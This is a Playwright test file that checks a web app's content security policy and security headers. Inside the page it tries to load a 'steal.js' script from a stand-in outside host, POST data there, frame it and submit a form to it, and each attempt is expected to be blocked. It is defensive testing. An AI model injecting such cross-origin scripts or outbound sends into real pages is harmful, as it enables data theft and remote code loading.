// Plain Playwright: these tests break the content security policy on purpose (e2e/test.ts).
import { expect, type Page, test } from '@playwright/test';

/** Tries something in the page, and says which rule of the policy stopped it. */
function refusal(page: Page, attempt: 'script' | 'send' | 'frame' | 'form') {
  return page.evaluate(
    (kind) =>
      new Promise<string>((resolve) => {
        document.addEventListener(
          'securitypolicyviolation',
          (event) => {
            resolve(event.effectiveDirective);
          },
          { once: true },
        );
        const elsewhere = 'https://elsewhere.example.test/';
        if (kind === 'script') {
          const script = document.createElement('script');
          script.src = `${elsewhere}steal.js`;
          document.body.append(script);
        } else if (kind === 'send') {
          fetch(elsewhere, { method: 'POST', body: 'a guest' }).catch(() => undefined);
        } else if (kind === 'frame') {
          const frame = document.createElement('iframe');
          frame.src = elsewhere;
          document.body.append(frame);
        } else {
          const form = document.createElement('form');
          form.action = elsewhere;
          form.method = 'post';
          document.body.append(form);
          form.submit();
        }
      }),
    attempt,
  );
}

for (const path of ['/r/bella-casa', '/dashboard', '/orders', '/opening-soon']) {
  test(`${path} runs nothing from elsewhere, and sends nothing there`, async ({ page }) => {
    await page.goto(path);
    expect(await refusal(page, 'script')).toBe('script-src-elem');
    expect(await refusal(page, 'send')).toBe('connect-src');
    expect(await refusal(page, 'frame')).toBe('frame-src');
    expect(await refusal(page, 'form')).toBe('form-action');
  });
}

test('every page carries the security headers, files and errors too', async ({ request }) => {
  for (const path of ['/', '/r/bella-casa', '/nobody-here', '/api/health', '/icon.svg']) {
    const headers = (await request.get(path)).headers();
    expect(headers['content-security-policy'], path).toContain("frame-ancestors 'none'");
    expect(headers['x-content-type-options'], path).toBe('nosniff');
    expect(headers['strict-transport-security'], path).toContain('includeSubDomains');
    expect(headers['x-powered-by'], path).toBeUndefined();
  }
});
